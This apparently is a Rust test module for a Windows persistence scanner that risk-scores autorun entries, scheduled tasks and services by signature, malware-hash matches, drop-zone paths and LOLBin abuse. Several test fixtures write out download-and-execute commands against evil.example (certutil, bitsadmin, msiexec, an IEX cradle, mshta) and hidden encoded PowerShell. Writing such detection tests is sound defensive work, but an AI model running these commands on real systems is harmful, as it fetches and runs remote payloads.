            Some("CURE test fixture #1 (placeholder string hash)"),
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("Known Malware Hash")));
    }

    #[test]
    fn known_bad_hash_overrides_low_heuristic_score() {
        let scored = score_with_signals(
            &entry("toolkit", r"C:\Users\bob\toolkit.exe"),
            SignatureStatus::Unsigned,
            Some("CURE demo fixture"),
        );
        assert_eq!(scored.score, 20); // score itself stays honest...
        assert_eq!(scored.risk, RiskLevel::HighRisk); // ...but the IOC wins
    }

    // ---- verdict precedence pairs (levels 1-5, strongest first) ----

    #[test]
    fn precedence_hash_beats_valid_signature_with_provenance() {
        let scored = score_with_signals(
            &entry("signed-tool", r"C:\Program Files\Vendor\signed-tool.exe"),
            SignatureStatus::ValidSigned,
            Some("Evil Fixture"),
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        let reason = scored
            .evidence
            .iter()
            .find(|r| r.detail().starts_with("Known Malware Hash"))
            .expect("hash evidence present");
        // Operator sees WHAT matched and from WHICH feed — never a bare chip.
        assert!(
            reason.detail().contains("Evil Fixture"),
            "evidence: {}",
            reason.detail()
        );
        assert!(
            reason.detail().contains("DEMO"),
            "evidence: {}",
            reason.detail()
        );
    }

    #[test]
    fn precedence_hash_beats_invalid_signature() {
        let scored = score_with_signals(
            &entry("bad", r"C:\Users\bob\bad.exe"),
            SignatureStatus::Invalid,
            Some("Evil Fixture"),
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("Known Malware Hash")));
    }

    #[test]
    fn precedence_invalid_alone_is_high() {
        let scored = score_with_signals(
            &entry("tool", r"C:\Users\bob\tool.exe"),
            SignatureStatus::Invalid,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Invalid Signature")));
    }

    #[test]
    fn precedence_valid_signature_discounts_without_hash() {
        let scored = score_with_signals(
            &entry("signed-tool", r"C:\Program Files\Vendor\signed-tool.exe"),
            SignatureStatus::ValidSigned,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Valid Signature")));
    }

    #[test]
    fn precedence_unsigned_alone_is_no_signal() {
        let scored = score_with_signals(
            &entry("tool", r"C:\tool.exe"),
            SignatureStatus::Unsigned,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert_eq!(scored.score, 0);
    }

    // ---- Detection Engine v2: gaps Defender leaves open -------------------

    #[test]
    fn certutil_urlcache_is_suspicious_even_when_signed() {
        // certutil was not on the v1 LOLBIN list: `-urlcache http://…` scored
        // 0 unless the binary path itself sat in a drop zone. Signed copy or
        // not, a certificate tool fetching a payload must not be Safe.
        let scored = score_with_signals(
            &entry(
                "Update Check",
                r"C:\Windows\System32\certutil.exe -urlcache -f http://evil.example/payload.exe %APPDATA%\p.exe",
            ),
            SignatureStatus::ValidSigned,
            None,
        );
        assert!(scored.risk == RiskLevel::Suspicious || scored.risk == RiskLevel::HighRisk);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("remote argument")));
        // Trust discounts are withheld for a LOLBin with hostile arguments:
        assert!(!scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Valid Signature")));
    }

    #[test]
    fn bitsadmin_transfer_is_suspicious() {
        let scored = score_with_signals(
            &entry(
                "Download Job",
                r"bitsadmin.exe /transfer job http://evil.example/x.exe C:\Users\Public\x.exe",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert!(scored.risk != RiskLevel::Safe);
    }

    #[test]
    fn msiexec_remote_package_is_suspicious() {
        let scored = score_with_signals(
            &entry(
                "Remote Install",
                r"msiexec.exe /i https://evil.example/x.msi /q",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert!(scored.risk != RiskLevel::Safe);
    }

    #[test]
    fn iex_cradle_fires_on_content_even_for_signed_helper() {
        // The cradle heuristic is deliberately NOT lolbin-gated: a signed
        // vendor helper whose autorun arguments contain an encoded IEX
        // payload is the classic signed-malware pattern.
        let scored = score_with_signals(
            &entry(
                "Helper",
                r#""C:\Program Files\Vendor\helper.exe" -run "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/x')""#,
            ),
            SignatureStatus::ValidSigned,
            None,
        );
        assert!(scored.risk != RiskLevel::Safe);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("fetch or execute remote/encoded")));
        // Content signal suppresses the Valid discount.
        assert!(!scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Valid Signature")));
    }

    #[test]
    fn plain_homepage_url_for_non_lolbin_stays_safe() {
        // A vendor widget opening its homepage must not be flagged: URLs stay
        // LOLBin-gated; only script hosts pay the remote-argument tax.
        let scored = score_with_signals(
            &entry(
                "VendorWidget",
                r#""C:\Program Files\Vendor\widget.exe" --open https://vendor.example/welcome"#,
            ),
            SignatureStatus::ValidSigned,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
    }

    #[test]
    fn unc_network_share_autorun_is_suspicious_for_any_program() {
        // A Startup entry running a payload straight off a share is a classic
        // Defender skip. Non-LOLBIN program: Suspicious floor, not silence.
        let scored = score_with_signals(
            &entry("Portable Tool", r"\\fileserver\share\tools\tool.exe /quiet"),
            SignatureStatus::Unknown,
            None,
        );
        assert!(scored.risk != RiskLevel::Safe);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("network share")));
    }

    #[test]
    fn programdata_autorun_is_suspicious_floor() {
        // ProgramData hosts both legit updaters and malware drops: half a
        // drop zone — a Suspicious floor that a valid signature can still
        // talk down.
        let scored = score_with_signals(
            &entry("Updater", r"C:\ProgramData\Acme\updater.exe"),
            SignatureStatus::Unsigned,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Suspicious);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("ProgramData/Roaming")));

        // Signed + trusted-publisher style: the -40 can still talk it down.
        let signed = score_with_signals(
            &entry("Updater", r"C:\ProgramData\Acme\updater.exe"),
            SignatureStatus::ValidSigned,
            None,
        );
        assert_eq!(signed.risk, RiskLevel::Safe);
    }

    #[test]
    fn roaming_autorun_is_suspicious_floor() {
        let scored = score_with_signals(
            &entry(
                "Sync",
                r"C:\Users\builder\AppData\Roaming\SyncApp\sync.exe /bg",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Suspicious);
    }

    #[test]
    fn scheduled_task_arguments_are_scored() {
        // The v1 gap: `Command: powershell.exe` + `Arguments: -enc AAAA…`
        // scored 0 because arguments lived outside `entry.command`. The
        // scorer now sees `scorer_command()` (command + attached arguments).
        let mut task = entry(
            "SystemCheck",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        );
        task = task.with_arguments(Some("-nop -w hidden -enc AAAA1000chars".to_string()));
        let scored = score_with_signals(&task, SignatureStatus::Unknown, None);
        assert!(scored.risk != RiskLevel::Safe);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("encoded command or hidden window")));

        // And the stable id is untouched by argument material:
        let bare = entry(
            "SystemCheck",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        );
        assert_eq!(task.id, bare.id);
    }

    #[test]
    fn scheduled_task_second_action_is_scored() {
        // Multi-action tasks: action 2's command used to be invisible.
        let mut task = entry("Maintenance", r"C:\Windows\System32\cleanmgr.exe");
        task = task.with_arguments(Some(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -enc AAAA ; ".to_string(),
        ));
        let scored = score_with_signals(&task, SignatureStatus::Unknown, None);
        assert!(scored.risk != RiskLevel::Safe);
    }

    #[test]
    fn normal_signed_task_arguments_stay_safe() {
        // Guard against over-firing: a perfectly normal task with ordinary
        // arguments must remain Safe.
        let mut task = entry("DiskCleanup", r"C:\Windows\System32\cleanmgr.exe");
        task = task.with_arguments(Some("/autoclean /d C:".to_string()));
        let scored = score_with_signals(&task, SignatureStatus::Unknown, None);
        assert_eq!(scored.risk, RiskLevel::Safe);
    }

    #[test]
    fn precedence_service_hash_beats_valid_signature() {
        let rec = crate::fixtures::safe_service_record();
        let scored = score_service(
            &rec,
            false,
            SignatureStatus::ValidSigned,
            Some("Svc Fixture"),
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored.evidence.iter().any(|r| {
            r.detail().starts_with("Known Malware Hash") && r.detail().contains("Svc Fixture")
        }));
    }

    #[test]
    fn precedence_service_invalid_alone_is_high() {
        let mut rec = crate::fixtures::review_service_record();
        rec.image_path = r"C:\cure-synth\svc\CURE-SYNTH-agent.exe --service".to_string();
        let scored = score_service(&rec, false, SignatureStatus::Invalid, None);
        assert_eq!(scored.risk, RiskLevel::HighRisk);
    }

    // ---- component-wise path matching (F-09) ----

    #[test]
    fn tokens_match_whole_components_only() {
        // True component hits.
        assert!(path_has_token(
            "c:/program files/app/app.exe",
            "program files"
        ));
        assert!(path_has_token("c:/windows/system32/svc.exe", "system32"));
        assert!(path_has_token(
            "c:/users/bob/appdata/local/temp/x.exe",
            "appdata/local/temp"
        ));
        assert!(path_has_token("c:/users/public/x.exe", "users/public"));
        assert!(path_has_token("c:/users/bob/downloads/x.exe", "downloads"));
        // Substring lookalikes must NOT match.
        assert!(!path_has_token(
            "c:/program files-fake/app/app.exe",
            "program files"
        ));
        assert!(!path_has_token(
            "c:/tools/mysystem32backup/x.exe",
            "system32"
        ));
        assert!(!path_has_token("c:/my-downloads/x.exe", "downloads"));
        // Multi-segment tokens must be consecutive components.
        assert!(!path_has_token(
            "c:/users/bob/appdata/x/local/temp/x.exe",
            "appdata/local/temp"
        ));
        assert!(!path_has_token("c:/users/bob/public/x.exe", "users/public"));
        // Degenerate inputs.
        assert!(!path_has_token("", "system32"));
        assert!(!path_has_token("c:/x.exe", ""));
    }

    #[test]
    fn spoofed_trusted_dir_loses_discount() {
        // …\Program Files-fake\… earned −20 under substring matching.
        let scored = score_with_signals(
            &entry("tool", r"C:\Program Files-fake\Vendor\tool.exe"),
            SignatureStatus::Unknown,
            None,
        );
        assert!(
            !scored
                .evidence
                .iter()
                .any(|r| r.detail().starts_with("-20")),
            "reasons: {:?}",
            scored.evidence
        );
    }

    #[test]
    fn service_needs_hash_uses_component_matching() {
        assert!(!service_needs_hash(
            r"C:\Program Files\App\svc.exe",
            Some(std::path::Path::new(r"C:\Program Files\App\svc.exe")),
        ));
        // Lookalike dir is NOT trusted → hashing required.
        assert!(service_needs_hash(
            r"C:\Program Files-fake\App\svc.exe",
            Some(std::path::Path::new(r"C:\Program Files-fake\App\svc.exe")),
        ));
        assert!(!service_needs_hash(r"C:\x\svc.exe", None));
    }

    #[test]
    fn hash_reason_caps_description_and_names_feed() {
        let long = "x".repeat(500);
        let reason = hash_hit_reason(&long);
        assert!(reason.starts_with("Known Malware Hash ["));
        assert!(reason.contains("DEMO"));
        assert!(reason.ends_with('…'));
        // 120 capped chars + fixed prefix/label overhead, nothing unbounded.
        assert!(reason.chars().count() < 120 + 100, "reason: {reason}");
        assert!(!reason.contains(&long[..200]));
    }

    // ---- live pipeline on Windows (real WinTrust + real files) ----

    #[cfg(windows)]
    #[test]
    fn live_pipeline_verifies_signed_system_binary_as_safe() {
        let system_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let notepad = Path::new(&system_root).join("System32").join("notepad.exe");
        if !notepad.is_file() {
            return;
        }
        let cmd = format!("{} /newinstance", notepad.display());
        let resolved = crate::signature::resolve_executable_path(&cmd).expect("notepad exists");
        let scored = score_entry(&entry("NotepadAutostart", &cmd), Some(resolved.as_path()));
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("-40 Valid Signature")));
    }

    #[cfg(windows)]
    #[test]
    fn live_pipeline_flags_tampered_copy_as_high_risk() {
        let system_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let source = Path::new(&system_root).join("System32").join("chkdsk.exe");
        if !source.is_file() {
            return;
        }
        // The fixture lives in a directory the test itself shapes into a drop
        // zone. Using the ambient %TEMP% instead made this test pass only on
        // profiles where Windows keeps TEMP under AppData\Local\Temp.
        let (_dir, zone) = drop_zone_fixture();
        let copy = zone.join("tampered-chkdsk.exe");
        let mut bytes = std::fs::read(&source).unwrap();
        let flip_at = bytes.len() / 2;
        bytes[flip_at] ^= 0xFF;
        std::fs::write(&copy, &bytes).unwrap();

        let cmd = format!("{}", copy.display());
        let scored = score_entry(&entry("DiskDoctor", &cmd), Some(copy.as_path()));
        // Tampering must never look like a trusted binary: on embedded-signed
        // systems the verdict is Invalid (+40); on catalog-only systems it
        // degrades to Unsigned (+10 alongside the other warning signs).
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored.evidence.iter().any(|r| {
            r.detail().starts_with("+40") || r.detail().starts_with("+10 Unsigned Binary")
        }));
        assert!(!scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("-40 Valid Signature")));
    }

    // ---- helpers (unchanged) ----

    /// A throwaway directory shaped to look like `…\AppData\Local\Temp`.
    ///
    /// Drop-zone scoring is component-wise on the *path string*, so the tests
    /// that need a drop zone must control the path rather than inherit
    /// whatever `%TEMP%` the host happens to use. The returned `TempDir` must
    /// be held by the caller for the test's lifetime.
    #[cfg(windows)]
    fn drop_zone_fixture() -> (tempfile::TempDir, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let zone = dir
            .path()
            .join("AppData")
            .join("Local")
            .join("Temp")
            .join("cure-fixture");
        std::fs::create_dir_all(&zone).unwrap();
        (dir, zone)
    }

    #[test]
    fn quoted_and_unquoted_paths_are_extracted() {
        assert_eq!(
            extract_program_path(r#""C:\Program Files\A\b.exe" --flag"#),
            r"C:\Program Files\A\b.exe"
        );
        assert_eq!(
            extract_program_path("C:\\tools\\x.exe -go"),
            r"C:\tools\x.exe"
        );
        assert_eq!(extract_program_path("justname"), "justname");
        assert_eq!(extract_program_path("   "), "");
    }

    #[test]
    fn randomized_names_detected_legit_names_pass() {
        assert!(looks_randomized("a7x9k2p9"));
        assert!(looks_randomized("a7x9k2p9.bat"));
        assert!(looks_randomized("xjqvzkwt"));
        assert!(!looks_randomized("Backup2016.cfg"));
        assert!(!looks_randomized("WindowsDefender"));
        assert!(!looks_randomized("svchost"));
        assert!(!looks_randomized("Update"));

        // Standard developer tools and versioned names are NOT randomized
        assert!(!looks_randomized("python.exe"));
        assert!(!looks_randomized("python312.exe"));
        assert!(!looks_randomized("python3.11.exe"));
        assert!(!looks_randomized("node.exe"));
        assert!(!looks_randomized("node-v20.exe"));
        assert!(!looks_randomized("rustc.exe"));
        assert!(!looks_randomized("cargo-clippy.exe"));
        assert!(!looks_randomized("ffmpeg-x64.exe"));

        // Spoofed prefix with long randomized string IS detected as randomized
        assert!(looks_randomized("python_9823749823.exe"));
        assert!(looks_randomized("node_9823749823.exe"));
        assert!(looks_randomized("python1234567890.exe"));
        assert!(looks_randomized("a3f8k2m9x1-x64.exe"));
    }

    #[test]
    fn risk_level_boundaries() {
        assert_eq!(risk_level(14), RiskLevel::Safe);
        assert_eq!(risk_level(15), RiskLevel::Suspicious);
        assert_eq!(risk_level(39), RiskLevel::Suspicious);
        assert_eq!(risk_level(40), RiskLevel::HighRisk);
    }

    // ---- service scoring (synthetic fixtures, injected signals) ----

    #[test]
    fn safe_service_stays_safe() {
        let record = crate::fixtures::safe_service_record();
        let scored = score_service(&record, false, SignatureStatus::ValidSigned, None);
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert_eq!(scored.attack.id, "T1543.003");
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Valid Signature")));
        // Evidence rows exist but carry no score.
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Automatic")));
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("LocalSystem")));
    }

    #[test]
    fn dropzone_service_without_signature_is_suspicious() {
        let mut record = crate::fixtures::review_service_record();
        record.image_path =
            r"C:\Users\CURE-SYNTH\AppData\Local\Temp\CURE-SYNTH-agent.exe --service".to_string();
        let scored = score_service(&record, false, SignatureStatus::Unknown, None);
        assert_eq!(scored.risk, RiskLevel::Suspicious);
        assert!(scored.score >= 15 && scored.score < 40);
    }

    #[test]
    fn missing_service_image_is_strong_evidence() {
        let record = crate::fixtures::high_missing_service_record();
        let scored = score_service(&record, true, SignatureStatus::Unknown, None);
        assert!(scored.score >= 30);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("missing from disk")));
    }

    #[test]
    fn invalid_signature_forces_high_risk_service() {
        // Non-trusted image: +40 invalid with no trusted discount.
        let mut record = crate::fixtures::review_service_record();
        record.image_path = r"C:\cure-synth\svc\CURE-SYNTH-agent.exe --service".to_string();
        let scored = score_service(&record, false, SignatureStatus::Invalid, None);
        assert_eq!(scored.risk, RiskLevel::HighRisk);
    }

    #[test]
    fn known_hash_forces_high_risk_service() {
        let record = crate::fixtures::safe_service_record();
        let scored = score_service(
            &record,
            false,
            SignatureStatus::ValidSigned,
            Some("synthetic fixture"),
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("Known Malware Hash")));
    }

    #[test]
    fn hash_lookup_bounded_to_untrusted_images() {
        let dir = tempfile::tempdir().unwrap();
        let exe = dir.path().join("svc.exe");
        std::fs::write(&exe, b"MZ").unwrap();
        assert!(!service_needs_hash(
            r"C:\Windows\System32\svc.exe",
            Some(&exe)
        ));
        assert!(service_needs_hash(
            r"C:\cure-synth\Temp\svc.exe",
            Some(&exe)
        ));
        assert!(!service_needs_hash(r"C:\cure-synth\Temp\svc.exe", None));
    }

    #[test]
    fn com_guid_names_do_not_earn_random_points() {
        let entry = PersistenceEntry::new(
            PersistenceSource::ComHijack,
            "{0003000A-0000-0000-C000-000000000046} InprocServer32",
            r"C:\Windows\System32\ole32.dll",
            r"HKCU\Software\Classes\CLSID\{0003000A-0000-0000-C000-000000000046}\InprocServer32",
        );
        let scored = score_with_signals(&entry, SignatureStatus::Unknown, None);
        assert!(
            !scored
                .evidence
                .iter()
                .any(|r| r.detail().contains("randomly generated")),
            "CLSID names must not earn random-name points: {scored:?}"
        );
    }

    #[test]
    fn treat_as_targets_are_evidence_not_programs() {
        assert!(is_bare_guid("{D3E34B21-9D75-101A-8C3D-00AA001A1652}"));
        assert!(!is_bare_guid(r"C:\Windows\System32\ole32.dll"));
        assert!(!is_bare_guid(""));
        let entry = PersistenceEntry::new(
            PersistenceSource::ComHijack,
            "{0003000A-0000-0000-C000-000000000046} TreatAs",
            "{D3E34B21-9D75-101A-8C3D-00AA001A1652}",
            r"HKCU\Software\Classes\CLSID\{0003000A-0000-0000-C000-000000000046}\TreatAs",
        );
        let scored = score_with_signals(&entry, SignatureStatus::Unknown, None);
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("TreatAs")));
    }

    #[test]
    fn attack_info_covers_every_source() {
        use crate::model::PersistenceSource::*;
        for source in [
            RegistryRun,
            StartupFolder,
            ScheduledTask,
            WindowsService,
            WmiSubscription,
            IfeoDebugger,
            AppInitDlls,
            ComHijack,
            FileHeuristic,
        ] {
            let info = attack_info_for(&source);
            assert!(!info.id.is_empty(), "missing ATT&CK id for {source:?}");
            assert!(!info.name.is_empty(), "missing ATT&CK name for {source:?}");
        }
    }

    // -----------------------------------------------------------------------
    // LOLBin scoring (F-LOLBIN-1): signed script hosts with suspicious
    // command-line arguments get no trusted/Valid discounts — heuristics
    // decide. regsvr32.exe joins the production list below.
    // -----------------------------------------------------------------------

    #[test]
    fn lolbin_powershell_hidden_encoded_stays_flagged() {
        let entry = crate::model::PersistenceEntry::new(
            crate::model::PersistenceSource::RegistryRun,
            "test",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -WindowStyle Hidden -EncodedCommand aABlAGwAbABvAA==",
            "HKCU\\Run",
        );
        let scored = score_with_signals(&entry, SignatureStatus::ValidSigned, None);
        // Desired: no -40 when powershell + hidden/encoded triggers
        assert_ne!(scored.risk, RiskLevel::Safe, "LOLBin powershell with Hidden+Encoded must not be Safe even when signed; got {:?} score {} reasons {:?}", scored.risk, scored.score, scored.evidence);
        assert!(scored.score >= 15, "should remain at least Suspicious");
    }

    #[test]
    fn lolbin_cmd_with_temp_payload_stays_flagged() {
        let entry = crate::model::PersistenceEntry::new(
            crate::model::PersistenceSource::RegistryRun,
            "test",
            r"C:\Windows\System32\cmd.exe /c C:\Users\bob\AppData\Local\Temp\payload.exe",
            "HKCU\\Run",
        );
        let scored = score_with_signals(&entry, SignatureStatus::ValidSigned, None);
        assert_ne!(
            scored.risk,
            RiskLevel::Safe,
            "cmd with Temp payload must not be Safe even when signed; got {:?} {:?}",
            scored.risk,
            scored.evidence
        );
    }

    #[test]
    fn lolbin_mshta_with_http_stays_flagged() {
        // Remote-arg heuristic (F-LOLBIN-1 step 4): mshta + URL now fires
        // on its own, so no blanket rule is needed for this case.
        let entry = crate::model::PersistenceEntry::new(
            crate::model::PersistenceSource::RegistryRun,
            "test",
            r"C:\Windows\System32\mshta.exe http://evil.example.com/payload.hta",
            "HKCU\\Run",
        );
        let scored = score_with_signals(&entry, SignatureStatus::ValidSigned, None);
        // +25 remote-arg, discounts withheld → Suspicious, never Safe.
        assert_ne!(
            scored.risk,
            RiskLevel::Safe,
            "mshta with http should not be Safe even when signed; got {:?} {:?}",
            scored.risk,
            scored.evidence
        );
    }

    #[test]
    fn lolbin_rundll32_with_temp_dll_stays_flagged() {
        let entry = crate::model::PersistenceEntry::new(
            crate::model::PersistenceSource::RegistryRun,
            "test",
            r"C:\Windows\System32\rundll32.exe C:\Users\bob\AppData\Local\Temp\evil.dll,Entry",
            "HKCU\\Run",
        );
        let scored = score_with_signals(&entry, SignatureStatus::ValidSigned, None);
        assert_ne!(
            scored.risk,
            RiskLevel::Safe,
            "rundll32 with Temp DLL must not be Safe even when signed; got {:?} {:?}",
            scored.risk,
            scored.evidence
        );
    }

    #[test]
    fn lolbin_helper_is_pure() {
        // Production helper (was test-local before the fix).
        assert!(is_lolbin_program("c:/windows/system32/powershell.exe"));
        assert!(is_lolbin_program("powershell.exe"));
        assert!(is_lolbin_program("c:/tool/cmd.exe"));
        assert!(is_lolbin_program("c:/windows/system32/regsvr32.exe"));
        assert!(!is_lolbin_program("c:/windows/system32/notepad.exe"));
        assert!(!is_lolbin_program("c:/tools/evilpowershell.exe"));
        assert!(!is_lolbin_program(""));
    }

    #[cfg(windows)]
    #[test]
    fn lolbin_cmd_percent_temp_expands_to_drop_zone() {
        // %TEMP% must expand before token matching (F-LOLBIN-1 step 3), so
        // the drop-zone heuristic fires and discounts are withheld.
        // The expansion is pinned to a fixture value so this never depends on
        // where the running machine keeps its TEMP.
        let entry = crate::model::PersistenceEntry::new(
            crate::model::PersistenceSource::RegistryRun,
            "test",
            r"C:\Windows\System32\cmd.exe /c %TEMP%\payload.exe",
            "HKCU\\Run",
        );
        let expand = |s: &str| s.replace("%TEMP%", r"C:\Users\fixture\AppData\Local\Temp");
        let scored = score_with_expander(&entry, SignatureStatus::ValidSigned, None, &expand);
        assert!(
            scored
                .evidence
                .iter()
                .any(|r| r.detail().starts_with("+30")),
            "expanded %TEMP% must hit the drop-zone token: {:?}",
            scored.evidence
        );
        assert_ne!(
            scored.risk,
            RiskLevel::Safe,
            "cmd with %TEMP% payload must not be Safe even when signed: {:?}",
            scored.evidence
        );
    }

    /// The seam above must not have been papered over: the real expander
    /// still expands, and an UNEXPANDED `%TEMP%` still fails to match.
    #[cfg(windows)]
    #[test]
    fn expansion_seam_matches_production_behaviour() {
        let entry = crate::model::PersistenceEntry::new(
            crate::model::PersistenceSource::RegistryRun,
            "test",
            r"C:\Windows\System32\cmd.exe /c %TEMP%\payload.exe",
            "HKCU\\Run",
        );
        let identity = |s: &str| s.to_string();
        let pinned = |s: &str| s.replace("%TEMP%", r"C:\Users\fixture\AppData\Local\Temp");

        // With a fixture drop zone the pinned expander fires the heuristic.
        assert!(
            score_with_expander(&entry, SignatureStatus::ValidSigned, None, &pinned)
                .evidence
                .iter()
                .any(|r| r.detail().starts_with("+30"))
        );

        // Without expansion the literal `%TEMP%` is not a drop-zone token:
        // proves the +30 comes from expansion, not from the constant.
        assert!(
            !score_with_expander(&entry, SignatureStatus::ValidSigned, None, &identity)
                .evidence
                .iter()
                .any(|r| r.detail().starts_with("+30"))
        );

        // The real expander is wired in and is not the identity function
        // (unless the environment genuinely defines %TEMP%, which Windows does).
        let expanded = expand_command(&entry.command);
        assert!(
            !expanded.contains("%TEMP%"),
            "production expansion left %TEMP% unexpanded: {:?}",
            expanded
        );
    }

    /// Benign LOLBin uses that must stay Safe under ValidSigned, each
    /// checked Run-key style AND .lnk style (same command, `.lnk` name):
    /// after the F-LNK-1 scanner change both styles share one pipeline,
    /// so their scores must be identical.
    #[test]
    fn lolbin_benign_controls_stay_safe_both_styles() {
        let cases = [
            (
                "rundll32-shell32",
                r"C:\Windows\System32\rundll32.exe shell32.dll,Control_RunDLL",
            ),
            (
                "rundll32-legit",
                r"C:\Windows\System32\rundll32.exe C:\Windows\System32\legit.dll,Entry",
            ),
            (
                "ps-file",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File C:\Program Files\Vendor\tool.ps1",
            ),
            (
                "cmd-bat",
                r"C:\Windows\System32\cmd.exe /c C:\Windows\System32\something.bat",
            ),
            (
                "mshta-local",
                r"C:\Windows\System32\mshta.exe C:\Windows\help\local.hta",
            ),
        ];
        for (label, command) in cases {
            let run_entry = crate::model::PersistenceEntry::new(
                crate::model::PersistenceSource::RegistryRun,
                label,
                command,
                "HKCU\\Run",
            );
            let lnk_entry = crate::model::PersistenceEntry::new(
                crate::model::PersistenceSource::StartupFolder,
                format!("{label}.lnk"),
                command,
                format!("C:\\Startup\\{label}.lnk"),
            );
            let run_scored = score_with_signals(&run_entry, SignatureStatus::ValidSigned, None);
            let lnk_scored = score_with_signals(&lnk_entry, SignatureStatus::ValidSigned, None);
            assert_eq!(
                run_scored.score, lnk_scored.score,
                "{label}: Run-key vs .lnk style must score identically"
            );
            assert_eq!(
                run_scored.risk,
                RiskLevel::Safe,
                "{label}: benign control must stay Safe, got {:?} {:?}",
                run_scored.risk,
                run_scored.evidence
            );
        }
    }

    /// Broadcast check over the same benign set with Unknown signature:
    /// no discounts apply, yet nothing may cross into Suspicious either.
    #[test]
    fn lolbin_benign_controls_stay_safe_unsigned() {
        for command in [
            r"C:\Windows\System32\rundll32.exe shell32.dll,Control_RunDLL",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File C:\Program Files\Vendor\tool.ps1",
            r"C:\Windows\System32\cmd.exe /c C:\Windows\System32\something.bat",
            r"C:\Windows\System32\mshta.exe C:\Windows\help\local.hta",
        ] {
            let entry = crate::model::PersistenceEntry::new(
                crate::model::PersistenceSource::RegistryRun,
                "test",
                command,
                "HKCU\\Run",
            );
            let scored = score_with_signals(&entry, SignatureStatus::Unknown, None);
            assert_eq!(
                scored.risk,
                RiskLevel::Safe,
                "benign control must stay Safe unsigned too: {command} -> {:?} {:?}",
                scored.risk,
                scored.evidence
            );
        }
    }
}
